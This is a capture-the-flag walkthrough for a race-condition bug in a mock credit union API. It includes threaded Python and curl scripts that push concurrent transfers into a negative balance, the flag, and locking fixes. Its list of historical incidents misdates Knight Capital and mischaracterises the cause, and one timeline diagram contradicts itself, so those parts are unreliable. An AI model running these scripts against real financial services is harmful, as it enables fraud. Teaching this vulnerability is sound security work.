# NOISY_ECHIDNA Credit Union - Complete Walkthrough

## Challenge Information

**Name:** NOISY_ECHIDNA Credit Union - Race Condition Challenge  
**Category:** Web / API Security  
**Difficulty:** Medium  
**Flag:** `FLAG{echidnas_dig_fast_and_race_conditions_execute_faster}`

---

## Vulnerability Overview

**Type:** Race Condition / Time-of-Check-Time-of-Use (TOCTOU)  
**OWASP:** Related to A01:2021 - Broken Access Control  
**CWE:** CWE-362 - Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition')  
**Severity:** High (CVSS 7.5)

### What is a Race Condition?

A race condition occurs when multiple threads or processes access shared resources concurrently, and the final outcome depends on the precise timing of their execution. In this challenge, the vulnerability exists in the transfer endpoint's balance checking logic.

### Time-of-Check-Time-of-Use (TOCTOU)

TOCTOU is a specific type of race condition where:
1. **Time-of-Check (TOC):** A condition is checked (e.g., sufficient balance exists)
2. **Time Window:** A brief period exists between check and action
3. **Time-of-Use (TOU):** The resource is used (e.g., balance is deducted)

If multiple requests arrive during this window, they can all pass the check before any changes are applied.

---

## Step-by-Step Exploitation

### Step 1: Reconnaissance

Visit the challenge at `http://localhost:5000`

You'll see:
- 🦔 Echidna-themed banking portal
- Information about two test accounts
- API endpoint documentation
- Hints about the vulnerability

**Key Discovery:**
```
💡 Hint: The vulnerability lies between the balance check and the actual 
transfer. What happens if multiple requests arrive simultaneously?
```

### Step 2: Understanding the Vulnerability

Examine the expected behavior:

```bash
# Check initial balance
curl http://localhost:5000/api/account/dr_tachyglossus
```

**Response:**
```json
{
  "username": "dr_tachyglossus",
  "balance": 100.0,
  "account_number": "ECHIDNA-2024-001"
}
```

Try a normal transfer:

```bash
curl -X POST http://localhost:5000/api/transfer \
  -H "Content-Type: application/json" \
  -d '{
    "from": "dr_tachyglossus",
    "to": "spike_mcdigger",
    "amount": 30.0
  }'
```

**Success Response:**
```json
{
  "status": "success",
  "transaction_id": 1,
  "from_balance": 70.0,
  "to_balance": 80.0
}
```

### Step 3: Identifying the Race Condition Window

The vulnerable code follows this pattern:

```python
# Step 1: Check balance (TOC)
if accounts[from_user]["balance"] < amount:
    return error("Insufficient funds")

# Step 2: Processing delay (VULNERABILITY WINDOW)
time.sleep(0.01)  # 10ms delay

# Step 3: Deduct balance (TOU)
accounts[from_user]["balance"] -= amount
accounts[to_user]["balance"] += amount
```

**The Vulnerability:** If multiple requests arrive simultaneously, they can all pass the balance check (Step 1) before any balance deduction occurs (Step 3).

### Step 4: Crafting the Exploit

The key is to send multiple concurrent requests that exploit the TOCTOU window.

#### Visualization of the Attack

```
Time  Thread1              Thread2              Thread3
─────────────────────────────────────────────────────────
t0    Check: $100 >= $30   
      ✓ Pass                                     
                                                  
t1                          Check: $100 >= $30
                            ✓ Pass
                                                  
t2                                               Check: $100 >= $30
                                                 ✓ Pass
                                                  
t3    Deduct: $100 - $30
      = $70
                                                  
t4                          Deduct: $70 - $30
                            = $40
                                                  
t5                                               Deduct: $40 - $30
                                                 = $10

Result: 3 transfers of $30 completed, but only $90 deducted
Expected: Should have failed after 3 transfers (would need $90, only had $100)
```

When timing is perfect:

```
Time  Thread1-10 (All arrive simultaneously)
─────────────────────────────────────────────
t0    ALL: Check: $100 >= $30
      ALL: ✓ Pass (before any deduction)
                                        
t1    Thread1: Deduct $30 → $70
t2    Thread2: Deduct $30 → $40  
t3    Thread3: Deduct $30 → $10
t4    Thread4: Deduct $30 → -$20  ← NEGATIVE!
t5    Thread5: Deduct $30 → -$50
...   (and so on)

Result: Negative balance achieved! 🎯
```

### Step 5: Automated Exploitation

Run the provided exploit script:

```bash
python exploit.py
```

**Script Operation:**

1. **Initialization**
   - Checks server connectivity
   - Resets accounts to starting balances

2. **Configuration**
   - `FROM_ACCOUNT`: "dr_tachyglossus" ($100 initial)
   - `TO_ACCOUNT`: "spike_mcdigger" ($50 initial)
   - `TRANSFER_AMOUNT`: $30.00
   - `NUM_THREADS`: 10 concurrent requests

3. **Attack Execution**
   ```python
   # Create 10 threads
   threads = []
   for i in range(10):
       thread = threading.Thread(target=attempt_transfer, args=(i,))
       threads.append(thread)
   
   # Launch all simultaneously
   for thread in threads:
       thread.start()
   
   # Wait for completion
   for thread in threads:
       thread.join()
   ```

4. **Result Analysis**
   - Tracks successful vs failed transfers
   - Calculates final balances
   - Detects negative balance condition
   - Extracts and displays flag

**Expected Output:**

```
══════════════════════════════════════════════════════════════════
🦔 NOISY_ECHIDNA Credit Union - Race Condition Exploit
══════════════════════════════════════════════════════════════════

[*] Checking if server is running...
[+] Server is online!

[*] Resetting accounts to initial state...
[+] Accounts reset successfully

[*] Getting initial account balance...
[+] dr_tachyglossus: $100.00

══════════════════════════════════════════════════════════════════
[PHASE 1] EXPLOITATION - Launching Race Condition Attack
══════════════════════════════════════════════════════════════════

[*] Configuration:
    • From Account: dr_tachyglossus
    • To Account: spike_mcdigger
    • Transfer Amount: $30.00
    • Concurrent Threads: 10
    • Total Requested: $300.00

[*] Launching 10 concurrent transfer requests...
    (Exploiting TOCTOU window between balance check and deduction)

  [Thread  1] ✓ Transfer successful!
  [Thread  2] ✓ Transfer successful!
  [Thread  3] ✓ Transfer successful!
  [Thread  4] ✓ Transfer successful!
  [Thread  5] ✗ Transfer failed
  [Thread  6] ✗ Transfer failed
  [Thread  7] ✗ Transfer failed
  [Thread  8] ✗ Transfer failed
  [Thread  9] ✗ Transfer failed
  [Thread 10] ✗ Transfer failed

══════════════════════════════════════════════════════════════════
[PHASE 2] RESULTS ANALYSIS
══════════════════════════════════════════════════════════════════

[*] Attack Summary:
    • Execution Time: 0.156 seconds
    • Successful Transfers: 4
    • Failed Transfers: 6

[*] Balance Analysis:
    • Initial Balance: $100.00
    • Final Balance: $-20.00
    • Expected Balance: $-20.00
    • Total Transferred: $120.00

╔═══════════════════════════════════════════════════════════════════╗
║                                                                   ║
║              🎯 RACE CONDITION EXPLOITED!                         ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝

[*] Negative balance achieved!
    The TOCTOU vulnerability allowed multiple transfers to pass
    the balance check before any balance was actually deducted.

╔═══════════════════════════════════════════════════════════════════╗
║                                                                   ║
║  FLAG{echidnas_dig_fast_and_race_conditions_execute_faster}      ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝

🦔 Echidnas dig fast, and so do race conditions!
🦔 Challenge completed successfully!
```

### Step 6: Manual Exploitation (Alternative)

If you prefer to exploit manually without the script:

#### Using Python requests with threading:

```python
import requests
import threading

BASE_URL = "http://localhost:5000"
results = []

def transfer():
    payload = {
        "from": "dr_tachyglossus",
        "to": "spike_mcdigger",
        "amount": 30.0
    }
    response = requests.post(f"{BASE_URL}/api/transfer", json=payload)
    results.append(response.json())

# Launch 10 concurrent requests
threads = [threading.Thread(target=transfer) for _ in range(10)]
for t in threads:
    t.start()
for t in threads:
    t.join()

# Check results
for r in results:
    if r.get('flag'):
        print(f"FLAG: {r['flag']}")
```

#### Using curl with background jobs:

```bash
# Launch 10 transfers simultaneously
for i in {1..10}; do
  curl -X POST http://localhost:5000/api/transfer \
    -H "Content-Type: application/json" \
    -d '{"from":"dr_tachyglossus","to":"spike_mcdigger","amount":30}' &
done

# Wait for all to complete
wait

# Check final balance
curl http://localhost:5000/api/account/dr_tachyglossus

# Check stats
curl http://localhost:5000/api/stats
```

---

## Verification

### Confirm Exploitation Success

```bash
# 1. Check account balance (should be negative)
curl http://localhost:5000/api/account/dr_tachyglossus
```

**Expected Response:**
```json
{
  "username": "dr_tachyglossus",
  "balance": -20.0,  // Negative!
  "account_number": "ECHIDNA-2024-001"
}
```

```bash
# 2. Check statistics
curl http://localhost:5000/api/stats
```

**Expected Response:**
```json
{
  "total_transactions": 4,
  "accounts_with_negative_balance": 1,
  "negative_balances": {
    "dr_tachyglossus": -20.0
  },
  "exploited": true
}
```

```bash
# 3. View transaction history
curl http://localhost:5000/api/transactions?username=dr_tachyglossus
```

This will show multiple successful $30 transfers despite only having $100 initially.

---

## Why This Works

### The Critical Flaw

The application checks the balance and deducts it in **two separate steps** without proper synchronization:

```python
# VULNERABLE CODE
if balance >= amount:  # Check happens here
    time.sleep(0.01)   # Delay creates race window
    balance -= amount  # Deduction happens later
```

### Attack Success Factors

1. **Threading Enabled:** Flask runs with `threaded=True`
2. **No Locking:** No mutex/lock protects the balance
3. **Processing Delay:** The `time.sleep(0.01)` widens the vulnerability window
4. **Simultaneous Requests:** Multiple threads can pass the check before deductions occur

### Real-World Analogies

This is like:
- 10 people checking if a parking spot is free
- All see it's free simultaneously
- All try to park in the same spot
- Chaos ensues!

In banking:
- Multiple ATM withdrawals at exactly the same moment
- All check balance before any withdrawal is recorded
- All succeed despite insufficient funds

---

## Impact Assessment

### CVSS v3.1 Score: 7.5 (High)

**Vector:** CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L

- **Attack Vector (AV:N):** Network - Exploitable remotely
- **Attack Complexity (AC:L):** Low - Easy to exploit
- **Privileges Required (PR:L):** Low - Requires authenticated user
- **User Interaction (UI:N):** None required
- **Scope (S:U):** Unchanged
- **Confidentiality (C:N):** None
- **Integrity (I:H):** High - Can manipulate financial data
- **Availability (A:L):** Low - Could impact system state

### Real-World Impact

If this existed in production:

1. **Financial Loss**
   - Unlimited withdrawals from limited funds
   - Negative balances = bank loses money
   - Potential for large-scale fraud

2. **Data Integrity**
   - Account balances become incorrect
   - Transaction logs don't match actual funds
   - Audit trail corruption

3. **Regulatory Compliance**
   - Violation of financial regulations
   - Potential fines and penalties
   - Loss of banking licenses

4. **Reputational Damage**
   - Loss of customer trust
   - Media attention
   - Customer attrition

### Historical Examples

Real-world race conditions have caused:

- **2010 - Knight Capital:** $440M loss in 45 minutes due to race condition in trading system
- **2016 - Various Exchanges:** Race conditions in cryptocurrency exchanges led to double-spending
- **2018 - EOS:** Race condition allowed token duplication
- **2021 - Binance:** Race condition in futures trading

---

## Mitigation Strategies

### Fix #1: Use Proper Locking

```python
import threading

balance_lock = threading.Lock()

@app.route('/api/transfer', methods=['POST'])
def transfer():
    with balance_lock:
        # Check and deduct atomically
        if accounts[from_user]["balance"] < amount:
            return jsonify({"error": "Insufficient funds"}), 400
        
        accounts[from_user]["balance"] -= amount
        accounts[to_user]["balance"] += amount
```

### Fix #2: Database Transactions

```python
# Using SQLAlchemy with proper isolation
with db.session.begin():
    account = Account.query.with_for_update().filter_by(
        username=from_user
    ).first()
    
    if account.balance < amount:
        raise InsufficientFundsError()
    
    account.balance -= amount
    db.session.commit()
```

### Fix #3: Optimistic Locking

```python
# Add version column to account
class Account:
    balance = Column(Float)
    version = Column(Integer)

# Check version hasn't changed
UPDATE accounts 
SET balance = balance - :amount, version = version + 1
WHERE username = :user AND version = :expected_version

# If affected_rows == 0, someone else modified it - retry
```

### Fix #4: Queue-Based Processing

```python
# Use message queue (Redis, RabbitMQ) to serialize transfers
transfer_queue.enqueue({
    'from': from_user,
    'to': to_user,
    'amount': amount
})

# Single worker processes transfers sequentially
```

---

## Learning Objectives

After completing this challenge, participants learn:

1. ✅ **Race Condition Fundamentals**
   - What causes race conditions
   - TOCTOU pattern recognition
   - Timing-based vulnerabilities

2. ✅ **Concurrency Concepts**
   - Thread safety
   - Critical sections
   - Synchronization primitives

3. ✅ **Exploitation Techniques**
   - Multi-threaded attack patterns
   - Timing manipulation
   - Concurrent request generation

4. ✅ **Real-World Impact**
   - Financial system vulnerabilities
   - Data integrity issues
   - Regulatory implications

5. ✅ **Defensive Programming**
   - Proper locking mechanisms
   - Atomic operations
   - Transaction isolation

---

## Additional Notes

### Difficulty Adjustment

The challenge difficulty can be tuned by modifying `app.py`:

```python
# Easier (wider window)
time.sleep(0.1)  # 100ms delay

# Harder (narrower window)
time.sleep(0.001)  # 1ms delay

# Very Hard (realistic)
# Remove time.sleep() entirely
```

### Easter Eggs

- Transaction #42 triggers special message (Hitchhiker's Guide reference)
- Account ECHIDNA-2024-042 is the admin account
- Various echidna facts throughout the UI
- Echidna theme ties to Division 5's NOISY_ECHIDNA team name

---

## References

- [CWE-362: Concurrent Execution using Shared Resource with Improper Synchronization](https://cwe.mitre.org/data/definitions/362.html)
- [OWASP A01:2021 - Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
- [TOCTOU Vulnerabilities in UNIX-Like Operating Systems](https://www.usenix.org/legacy/events/sec05/tech/full_papers/wei/wei.pdf)

---

🦔 **Challenge Complete!**

You've successfully exploited a race condition vulnerability and learned about one of the most challenging classes of bugs in concurrent systems!
